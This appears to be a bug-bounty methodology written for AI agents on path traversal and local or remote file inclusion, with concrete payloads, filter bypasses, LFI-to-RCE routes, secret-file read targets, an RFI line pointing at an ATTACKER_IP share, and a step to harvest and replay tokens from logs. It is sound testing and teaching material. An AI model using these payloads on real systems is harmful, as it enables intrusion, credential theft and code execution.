---
class: lfi-path-traversal
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: SMB/UNC RFI on Windows, php://input, zip:// wrapper, race-window branches, container-token and access-log read targets, HTML-to-PDF sink, curl --path-as-is, three advisory-verified product CVEs — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (File path traversal — payload forms, obstacle bypasses, prevention; accessed 2026-12-02), OWASP Web Security Testing Guide (Testing for File Inclusion / Local File Inclusion — wrapper forms, truncation, RFI gating; accessed 2026-12-02), Synacktiv (PHP filters chain, php_filter_chain_generator; accessed 2026-12-02), PHP manual (filesystem null-byte notes — 5.3.4 fix; stream wrappers; allow_url_include/expect defaults; accessed 2026-12-02), nginx-devel alias-traversal thread + Acunetix off-by-slash (accessed 2026-12-02), Spring Security advisories (static-resource traversal CVE family; accessed 2026-12-02); corpus: 97 writeup files (marker-gated; internal coverage ledger); supplement 1 2026-12-15: rewritten from aw-junaid/bug-bounty (LFI and RFI methodology + Local and Remote File Inclusion cheat sheet; MIT; accessed 2026-12-15) — additions-only, deltas verified against NVD and vendor advisories"
---

# LFI / Path Traversal Methodology

Companion overview: [[lfi-path-traversal]]. Tools are named in prose; the
tools vault owns their reference pages. Ecosystem-specific escalation
(PHP wrapper and deserialization internals, servlet-container
normalization quirks, archive-library behavior) lives in the technology
vault's units — this methodology owns the class-generic path to them.
Single-request, low-volume discipline throughout: read only files
created for the test or non-sensitive fixtures to prove reach, gate every
write or state-changing action behind separate agreement, and never
exfiltrate production secrets to prove a point when a benign marker file
proves the same boundary.

## 1. The LFI/path-traversal model in one page

Caller-controlled input selects a filesystem path; the application
resolves and opens it outside the resource set the feature was meant to
allow. An open alone is not the finding — the application opens files by
design. The finding is the **path-selection failure**, and its impact is
set by two facts: what the resolved path *reached*, and how the sink
*disposed* of the bytes (returned, included/executed, rendered, or
written). Work the chain in order: find the sink, confirm the read,
learn the disposition, map what the path reaches, defeat the filter,
and — where the disposition is execution — route in code.

### Where the money is (triage priority)

1. **Include sink in an execute-the-file engine** (PHP
   `include`/`require`) — read becomes RCE; the highest ceiling.
2. **Arbitrary file read of secrets** — app config with DB/cloud
   credentials, private keys, framework `.env`, source for a second bug.
3. **Write primitive** — upload/extraction traversal into the webroot or
   a startup path; a write into executed territory is RCE.
4. **`/proc` self-inspection** — `environ`, `cmdline`, `fd/*` leak
   secrets and the live request even when the obvious config files are
   out of reach.
5. **Blind / oracle-only read** — error-based filter-chain oracle, or
   boolean/timing differentials; slower, still disclosure.

### Triage intake — four answers that set the plan

1. **Disposition: read or include?** Does the selected file's content
   come *back as bytes* (read — request `?file=` and a known text file),
   or is it *interpreted* (include — request a `.php` file you can read
   and see whether its source returns or it executes)? This decides
   whether Phase 2's RCE branches exist at all.
2. **Engine and OS at the sink.** PHP / Java / Python / Node / .NET /
   a static server, on Linux or Windows — decides wrapper availability,
   whether inclusion executes, and which canonicalization rules and
   suffix tricks apply.
3. **Prefix and suffix constraints.** Is a base directory prepended? Is
   an extension forced on the end? Is the input a full path, a filename
   only, or a fragment? This sets which Phase 3 bypass you need.
4. **What is already confirmed?** Content returned / error differential
   only / nothing in-band — sets the starting phase and whether you are
   in the oracle fallback.

### Scope discipline (applies to every phase)

- Single-request probing; no recursive filesystem crawling beyond what
  the program agreed to.
- Prove read with a stable non-sensitive fixture (`/etc/hostname`,
  `/etc/passwd` as a reach marker, the app's own non-secret source, or a
  file you planted) before touching anything sensitive.
- Treat write and inclusion-to-RCE as state-changing: demonstrate with a
  benign marker, stop at proof, do not drop a live web shell on a
  production host without explicit authorization.
- Use test identities and planted files for any credential or
  execution claim.

## Phase 0 — Find the file sink

### 0.1 Path-shaped parameters

Intercept every request carrying a filename, path, or resource
reference. Parameter-name lexicon to flag in a param inventory:

    file filename path filepath dir folder document doc download
    load read view page template tpl theme skin lang locale
    include require module action item resource asset attachment
    name img image photo pdf report export log style content

A name is a reading cue, not a finding: `page` may be a safe enum, and a
plain `id` may index a path in a lookup table. Prefer route definitions,
template-loader configuration, and the actual `open`/`include` call site
over name-based guesses.

### 0.2 Classify control granularity

- **Full path / filename** (`file=report.pdf`): you likely control the
  whole leaf and can traverse — highest potential.
- **Prefixed** (app prepends a base directory): breakout needs traversal
  or an absolute-path bypass (Phase 3).
- **Suffixed** (app appends an extension): breakout needs a
  suffix-defeat (null byte on legacy, truncation on legacy, a wrapper,
  or a URL-ish terminator).
- **Indirect** (an ID maps to a path server-side): usually not this
  class unless the mapping itself is attacker-influenced.

### 0.3 Features that select files

Follow the feature, not just the endpoint: document/attachment download
and preview, image and media serving, template/theme/language selection,
report and invoice export, log and backup viewers, archive extraction
(entry names are the input), static-file routes behind a reverse proxy,
and any upload whose stored *filename* is caller-supplied (a write
sink). For upload and archive sinks, record two operations as in the
other injection classes — the **write** (who controls the stored path
and which directory it lands in) and the **trigger** (what later reads
or executes it).

### 0.4 Products that serve files by design

If the target is a known product with a file-serving or
template-inclusion feature, grep its advisory history for traversal and
inclusion CVEs before testing generically — a named CVE with a version
gate is faster and report-grade. Fingerprint server and framework
(headers, error pages, cookie names) first.

### 0.5 First 15 minutes checklist

- Inventory all path-shaped parameters across the surface.
- Classify prefix/suffix/granularity per candidate.
- Check upload, archive, template, and static-proxy routes.
- Drop a read canary (Phase 1) into every candidate in one pass.
- Fingerprint engine/OS and check the product for known CVEs.

## Phase 1 — Confirm with a canary

For this class the "canary" is a **known-stable file whose presence is
unambiguous**, read through the candidate in a single request.

### 1.1 Read canaries

    # Linux — reach markers (non-sensitive first)
    file=../../../../etc/hostname
    file=../../../../etc/passwd         # classic reach proof; root:x:0:0 line
    # Windows
    file=..\..\..\..\windows\win.ini    # [fonts]/[extensions] section
    file=/etc/passwd                    # absolute-path form (no traversal)

Use enough `../` to overshoot the depth — traversal past the filesystem
root is harmless, so over-climbing is safe and removes a guess. Expected
output: the literal file content in the response body (`root:x:0:0:` for
`passwd`, a `[fonts]`/`[extensions]` section header for `win.ini`).

### 1.2 Decision table — what came back

| Observed | Supports | Does not yet establish |
|---|---|---|
| Full file content returned | Read disposition confirmed; the path escaped the base | That an *include* executes, or that sensitive files are reachable |
| A different error for a valid-but-forbidden path vs a nonexistent one | A boolean oracle on path existence/permission | That content is extractable in-band |
| Same generic error for everything | Dead surface, egress/permission block, or transformed input | That the surface is safe — an absent signal is not a clean bill |
| A `.php` resource's **source** returns as text | The sink reads rather than includes (or a read wrapper is in play) | Execution |
| A `.php` resource **executes** (its output, not source) | Include disposition — Phase 2 RCE branches apply | Read-back of arbitrary non-PHP files in source form without a wrapper |

### 1.3 Read vs include — the disposition test

Point the candidate at a server-side PHP file you can also reach
normally (e.g. the app's own index). If the **rendered output** comes
back, the sink executes includes (LFI). If the **raw source** comes
back, the sink reads bytes (traversal). Confirm the read-vs-include
split before planning escalation — it determines whether Phase 2 is a
disclosure exercise or an RCE chain. On an include sink,
`php://filter/convert.base64-encode/resource=<target>` returns a file's
source as base64 *without executing it* — the standard way to read
source through an include, and itself a confirmation that wrappers are
available.

### 1.4 Blind / oracle fallback

When no content and no useful error returns:

- **Boolean oracle** — compare responses for a path that exists but is
  forbidden, a path that does not exist, and a valid read. Distinct
  status codes, lengths, or wording map existence and permission.
- **Error-based filter-chain oracle (PHP)** — crafted `php://filter`
  chains can leak a file's bytes one differential at a time through
  content-dependent errors/timeouts; slow, but it reads files with no
  content channel. The generator tooling (appendix) automates it.
- **Timing / out-of-band** — only meaningful when the *inclusion
  executes*: an included payload that performs DNS/HTTP egress confirms
  execution out-of-band. Pure file *read* has no outbound side effect to
  observe, so a silent read surface stays an in-band oracle problem.

### 1.5 Claim discipline

Record per claim: the exact parameter and payload, the file proven
reachable, the disposition (read/include) with its evidence, and the
limits. Use explicit states — observed, inferred, not observed, not
assessed. Reaching `/etc/passwd` proves traversal and read; it does
**not** by itself prove that application secrets, the include branch, or
a write primitive exist. Each is a separate question for Phase 2.

## Phase 2 — Map the capability / escalate

### 2.1 Read-target ladder (disclosure)

With a confirmed read, climb from reach to loot (non-sensitive proof
first, then only what the program authorizes):

- **OS and reach markers** — `/etc/passwd`, `/etc/hostname`, `win.ini`.
- **Application config and secrets** — framework env files (`.env`),
  database and cloud-credential config, `wp-config.php`,
  `config.php`-class files, connection strings. These are the common
  pivot into a second system.
- **Source code** — read the app's own source (via `php://filter`
  base64 on PHP, or directly where the sink returns bytes) to find
  further sinks, hardcoded secrets, and the include-path logic itself.
- **Keys and tokens** — SSH private keys under a user's `.ssh/`, API
  tokens, session files.
- **`/proc` self-inspection** — `/proc/self/environ` (process
  environment, often holding secrets and, on container platforms, the
  path to a credential endpoint), `/proc/self/cmdline` (launch
  arguments), `/proc/self/fd/*` (open file descriptors — logs and
  sockets by another name). These pay off when the obvious config paths
  are blocked or unknown.

### 2.2 Disposition is execution — LFI-to-RCE branches (PHP-dominant)

When Phase 1 proved the sink *includes* (executes), the goal shifts from
reading a file to routing executable content into a path the include
reaches. Each branch below is a mechanism; the deep, engine-specific
internals live in the technology vault's php unit (and its
deserialization unit for phar).

- **`php://filter` chains** — synthesize arbitrary PHP from the filter
  chain itself; the included "resource" need not exist and no upload is
  required. The single most reliable LFI-to-RCE route on a modern PHP
  include sink, because it needs only the include and iconv support.
  Generate the chain with the tooling in the appendix.
- **Log poisoning** — plant a PHP payload into a file the server writes
  (web-server access/error logs via a controlled `User-Agent` or request
  line; auth/mail/FTP logs via a controlled username or sender), then
  include that log so the payload executes. Requires read/include access
  to the log path; frequently defeated by permissions or by logs being
  symlinked to `/dev/stdout` in containers.
- **Session poisoning** — write attacker content into a value PHP stores
  in its session file (under the session save path), then include the
  session file. Viable when the session path is known/reachable and a
  stored field is attacker-controlled.
- **`/proc/self/environ`** — where the process environment is
  includable and a request-controlled value (e.g. `User-Agent`) lands in
  it, inclusion executes the injected payload with no log on disk.
- **Upload-and-include** — upload any file whose *bytes* contain PHP
  (regardless of extension/content-type), then include its stored path.
  The upload-validation bypass is the file-upload unit's; the inclusion
  is this class. A traversal in the *upload filename* that lands the file
  in executed territory collapses the two steps.
- **Wrapper-direct (config-gated)** — `data://text/plain;base64,...` and
  remote URL inclusion execute attacker source directly, but require
  `allow_url_include` (off by default since PHP 5.2); `expect://...`
  runs a command but needs the PECL expect extension. Check the config
  before investing — these are high-signal when present, absent by
  default.
- **phar:// deserialization** — including (or merely performing a
  filesystem op on) a crafted `.phar` triggers PHP object
  deserialization of its metadata; the gadget-chain mechanics belong to
  the deserialization unit of this vault and the php unit of the
  technology vault.

### 2.3 Disposition is write — the write primitive

Where the caller controls a *destination* path (upload filename, archive
entry name, backup/export target), traversal makes it an arbitrary file
write. The high-value targets: a web-executable directory (drop a
script → RCE), a startup or cron path, a config file an admin process
reads, or overwriting an existing served file. Prove with a benign
marker written to a non-destructive location first; gate any write into
executed territory behind explicit authorization.

### 2.4 Non-PHP read sinks

In Java, Python, Node, .NET and static servers, inclusion generally does
*not* execute the target as code, so the ceiling is usually read (and,
via upload/extraction, write). The escalation question becomes *what does
file read reach*: credentials and keys, source for a second bug, or a
file the application later trusts (a deserialization source, a loaded
config). Servlet-container and framework normalization quirks (the
parser-logic traversal class) are where these sinks break; name the
specific product CVE and dispatch its internals to the technology vault.

## Phase 3 — Defeat the filter

Each defense below is paired with the parser/filesystem disagreement
that defeats it. The filter and the resolver only have to disagree once;
combine techniques freely.

| Defense | Disagreement exploited | Payload shape (placeholders / constants) |
|---|---|---|
| Traversal string stripped **once**, non-recursively | Stripping the inner `../` reveals a new one | `....//....//....//etc/passwd`, `....\/` |
| URL-decode applied **once** before the check | The server/app decodes a layer the filter did not | `%2e%2e%2f%2e%2e%2fetc/passwd` (`../../`) |
| Superfluous **second** URL-decode after the check | A decode happens *after* validation | `%252e%252e%252f` → decoded twice → `../` |
| Non-standard encodings accepted by the resolver | Overlong/alternate UTF-8 the filter does not model | `..%c0%af`, `..%ef%bc%8f` |
| Base-folder **prefix required** | Include the required prefix, then climb out | `/var/www/images/../../../etc/passwd` |
| Forced **extension suffix** (`.php`/`.png`) | Terminate the string before the suffix | **legacy** null byte `...%00.png` (PHP <5.3.4); **legacy** path truncation (pad `./` past ~4096 to drop the suffix); a stream wrapper that ignores the suffix; `?`/`#` on URL-ish loaders |
| **Absolute path** blocked | Reach the file without a leading `/` | traversal from the known base (prefix row), or Windows drive/UNC forms |
| **Allowlist** of names/prefixes | Ad-hoc match the resolver does not share | prefix-match bypass (append traversal after an allowed value); substring tricks per the matcher |
| Reverse-proxy / static `alias` off-by-slash (nginx) | `location` prefix lacks the trailing slash its `alias` has | request `/static../` to climb out of the mapped directory |
| WAF / keyword block | Decode-layer or representation the WAF misses | encoding families, mixed case, nested encodings — depends on decode-hop count and order |
| Windows path rules | `/` and `\` interchangeable; `8.3`, UNC, ADS | `..\..\..\windows\win.ini`, drive-relative and UNC forms |

Notes that keep bypasses honest:

- **Version-gate the suffix tricks.** Null-byte truncation is dead at
  PHP 5.3.4 (all file functions reject NUL); path-length truncation is
  pre-5.3/5.4. On a modern PHP include sink, reach for `php://filter`
  (read source) or filter chains (RCE) instead of a null byte.
- **Validate the decode count.** `%252e` vs `%2e` depends on how many
  decode hops sit between the edge and the `open()`; map them before
  committing to double-encoding.
- **The off-by-slash is config-shaped.** It needs a specific
  `location`/`alias` mismatch and can be neutralized by `merge_slashes`
  and path-depth limits; treat multi-level climb as a hypothesis until a
  second file confirms it.

## Phase 4 — Report

### 4.1 Impact framing

Report what the resolved path reached and how the sink disposed of it,
not "the application reads files". State impact as a chain, not a
severity row: **caller prerequisites → violated boundary (what fixed
part of the path they controlled) → reached resource → demonstrated
consequence → unverified dependencies.** Keep read, execution, and write
as separate claims, each with its own evidence.

Illustrative chains (format, not a scoring table):

- unauthenticated caller → `file=` controls full leaf, read disposition
  → application DB-credential config returned → credential disclosure;
  lateral access to the database is a dependency, not established
- authenticated caller → template selector, include disposition →
  `php://filter` chain generates PHP → command output returned → remote
  code execution as the web identity
- authenticated uploader → filename controls destination → marker
  written under the webroot → arbitrary write; RCE if the directory is
  server-executable (verify the handler mapping before claiming it)

Two triage discounts to pre-empt. "It only reads `/etc/passwd`" — tie
the reach to what it enables next (the config path it makes addressable,
the source it exposes, the usernames it enumerates), do not re-assert the
read. "The null byte didn't work, so it's patched" — a failed legacy
trick is not a safe sink; report the *reachable* disposition (filter
chains, prefix bypass) you demonstrated, not the one that was blocked.

### 4.2 Evidence to capture

The exact request and parameter; the full returned content proving the
file (a distinctive line, not the whole secret where avoidable); the
disposition proof (source returned vs executed output vs file written);
the engine/OS fingerprint that justifies the escalation branch; and, for
delayed write/execute paths, the separate write and trigger evidence. A
triager must be able to reproduce the read in one request.

### 4.3 Remediation (report-grade) — code pairs

The durable fix is to stop passing caller input to filesystem APIs:
prefer an indirect map (caller picks an ID; server owns the path), and
where a path must be built, canonicalize and then verify containment.

```php
// VULNERABLE — caller controls the included path; include executes it
<?php
$page = $_GET['page'];
include "/var/www/pages/" . $page;      // ?page=../../../etc/passwd
                                        // ?page=php://filter/... → RCE
```

```php
// SECURE (Design A) — indirect map; caller never names a path
<?php
$pages = [                              // server-owned allowlist
    'home'    => '/var/www/pages/home.php',
    'contact' => '/var/www/pages/contact.php',
];
$key = $_GET['page'] ?? 'home';
if (!isset($pages[$key])) { http_response_code(404); exit; }
include $pages[$key];
```

```java
// SECURE (Design B) — canonicalize, then verify containment
File base = new File("/var/www/images").getCanonicalFile();
File target = new File(base, userInput).getCanonicalFile();
if (!target.toPath().startsWith(base.toPath())) {   // resolved, not string
    throw new SecurityException("path escapes base directory");
}
// safe to open target
```

Design B's rule: validate the **canonicalized** path (after the platform
resolves `.`, `..`, symlinks, and encoding), never the submitted string,
and compare against the resolved base — a string-prefix check on the raw
input is the defense traversal is built to beat. On PHP include sinks,
additionally keep `allow_url_include` off, do not build `include`/`require`
targets from request data, and prefer language-native loaders over
path-driven inclusion. On static servers, pair every `location` prefix
with a trailing-slash-consistent `alias` and enable slash
normalization. For upload/extraction sinks, resolve each destination (or
archive entry) against the intended directory and reject any that escapes
it, before writing a single byte.

## Appendix — tool mapping (tools vault owns the pages)

- **Burp Repeater / Intruder** — manual payload iteration and the
  built-in *Fuzzing - path traversal* payload list for sweeping encoded
  and nested traversal forms through a confirmed parameter.
- **php_filter_chain_generator** — builds the `php://filter` chain that
  synthesizes a chosen PHP payload for an include sink (LFI-to-RCE with
  no upload); the error-based oracle variant reads files blind.
- **ffuf / wordlist fuzzers** — drive LFI/traversal wordlists
  (filename and `../`-depth lists) against a candidate parameter;
  classify by response differential, not status alone.
- **dotdotpwn** — generates traversal pattern permutations
  (depth, encoding, OS variants) for a discovered sink.
- **interactsh / Burp Collaborator** — out-of-band confirmation only
  where the *inclusion executes* and performs egress; a pure read
  surface produces no callback.

## References

- PortSwigger Web Security Academy — File path traversal (payload forms,
  non-recursive stripping `....//`, single/double URL-encoding
  `%2e%2e%2f` / `%252e%252e%252f`, non-standard `..%c0%af` / `..%ef%bc%8f`,
  absolute-path and base-folder bypasses, null-byte suffix, Windows `..\`,
  canonicalize-and-verify prevention) — accessed 2026-12-02.
- OWASP Web Security Testing Guide — Testing for File Inclusion / Local
  File Inclusion (wrapper forms, path truncation, RFI gating) — accessed
  2026-12-02.
- Synacktiv — "PHP filters chain: what is it and how to use it" and the
  php_filter_chain_generator repository (filter-chain RCE, no
  `allow_url_include` required; error-based oracle companion post) —
  accessed 2026-12-02.
- PHP manual — filesystem null-byte security notes (NUL rejection in file
  functions as of 5.3.4), stream wrappers, `allow_url_include` /
  `expect` defaults — accessed 2026-12-02.
- nginx-devel alias-traversal thread and Acunetix off-by-slash note
  (`location`/`alias` trailing-slash mismatch) — accessed 2026-12-02.
- Spring Security advisories — static-resource path-traversal CVE family
  (functional-web-framework and versioned-resource variants; after-decode
  normalization) — accessed 2026-12-02.

## Supplement (2026-12-15) — additions from a third-party LFI/RFI methodology

Source: aw-junaid/bug-bounty (LFI and RFI methodology plus the Local and
Remote File Inclusion cheat sheet; MIT; accessed 2026-12-15), rewritten to
vault conventions. Diff verdict: the sources' core material — parameter
lexicon, encoded traversal families, null-byte/truncation suffix defeats,
`php://filter` source reads and filter-chain RCE, log/session/environ
poisoning, `data://`/`expect://` gating, phar deserialization, the nginx
off-by-slash, and the remediation designs — is already covered by Phases
0–4 above; only the deltas below survive. The sources' ownCloud GraphAPI
example is an exposed `phpinfo` endpoint (an information-disclosure bug,
not caller-controlled path selection) and was excluded; its campaign
statistics and lab anecdotes were dropped by the body-hygiene rule. CVE
facts verified against NVD/vendor advisories 2026-12-15.

### RFI over SMB — Windows PHP with `allow_url_include` off

A UNC path (`\\ATTACKER_IP\share\shell.php`) is resolved by the Windows
filesystem layer, not by PHP's URL-wrapper machinery, so
`include`/`require` fetch and execute it even where remote URL inclusion
is disabled. Serve an anonymously readable share (a Samba guest share or
impacket's smbserver) carrying the payload and point the include
parameter at the UNC path. Prerequisites to verify first: a Windows
target, SMB egress from the web process, and no filter blocking
backslash/UNC forms (the Phase 3 Windows row). Where an absolute-path
bypass already lands, UNC is in play.

### `php://input` — POST body as the included file

Add to the wrapper-direct family in 2.2: where `allow_url_include` is
actually on, `page=php://input` makes the raw POST body the included
source — PHP sent as the request body executes directly, no upload
needed. Same non-default gating as `data://`; check the config before
investing.

### `zip://` — execute an entry inside a stored archive

Where an upload has stored a zip-format polyglot under an image
extension in a reachable path, the zip wrapper includes an entry inside
it without extraction: `page=zip://uploads/payload.jpg%23payload.php`
(`%23` is the `#` separating archive from entry name). Unlike the
remote wrappers, `zip://` — like `phar://` — is a local stream wrapper
and is not gated by `allow_url_include`, so it extends the
upload-and-include branch wherever the zip extension is compiled in.

### Read-target additions (extend 2.1)

- **Container service-account tokens** —
  `/var/run/secrets/kubernetes.io/serviceaccount/token` (and the sibling
  `namespace` file) mounted into pods: readable through the sink it is a
  cluster-scoped credential. Prove the read and stop — do not replay it
  without explicit authorization.
- **Access logs as credential stores** — where the application (or an
  adjacent feature on the same host) passes authentication tokens in GET
  parameters, the web access log becomes loot: harvest the
  token-shaped values and replay one against a test account to turn a
  plain file read into a session-level impact claim.

### Race-window branches (extend 2.2)

- **phpinfo temp-file race** — where a `phpinfo()` page is reachable and
  file uploads are enabled, a multipart POST against it echoes the
  in-flight upload's temporary path (`/tmp/phpXXXXXX`). Loop: fire the
  upload, parse the temp name out of the response, include it before the
  request cleanup unlinks it. Automate the loop; it is a timing race by
  construction.
- **nginx client-body buffering** — where nginx fronts the PHP process
  and buffers large request bodies, the in-flight body file under
  nginx's client-body temp directory (distro-dependent;
  `/var/lib/nginx/body/` on Debian-family packages) can be included
  during a deliberately slow POST — the request body itself is the
  payload. Confirm the buffering config before spending requests.

### HTML-to-PDF renderers as read sinks

Export and report features that render submitted markup through
HTML-to-PDF engines resolve local file references inside that markup:
an inline SVG image whose source points at a local path is the
traversal carrier, and encoded path forms defeat naive `../` filters
applied before decoding. Add the renderer to the Phase 0.3 feature
inventory — the file selection hides in the markup, not a path
parameter.

### Class instances in product history (advisory-verified 2026-12-15)

- **ThinkPHP before 6.0.14, CVE-2022-47945** — LFI via the `lang`
  parameter, exploitable only where the language-pack feature is enabled
  (`lang_switch_on=true`): the `lang`/`locale` lexicon entries of 0.1
  are live homes for this class, gated on a non-default configuration.
- **Aerohive HiveOS / IQ Engine NetConfig through 10.0r8a,
  CVE-2020-16152** — unauthenticated HTTP requests plant PHP into a log
  file, then traverse to it; execution lands as root. The log-poisoning
  branch of 2.2 at product scale.
- **Gladinet CentreStack / Triofox, CVE-2025-11371** (through
  16.7.10368.56560, fixed 16.10.10408.56683; CISA KEV) — an
  unauthenticated Windows-backslash traversal on the storage download
  endpoint reads `Web.config`; the extracted machineKey then forges
  ViewState into deserialization RCE (CVE-2025-30406, the
  deserialization playbook's supplement carries it). The
  read-to-RCE ladder of 2.1/2.2 compressed into one product chain.

### Appendix addition

- **curl `--path-as-is`** — the HTTP client normalizes `/../` and `/./`
  dot segments out of the URL path before sending (RFC 3986 dot-segment
  removal); scripted traversal probes must set the flag or the payload
  never reaches the server. Audit any scripted client for the same
  normalizing behavior before blaming the target for a dead probe.
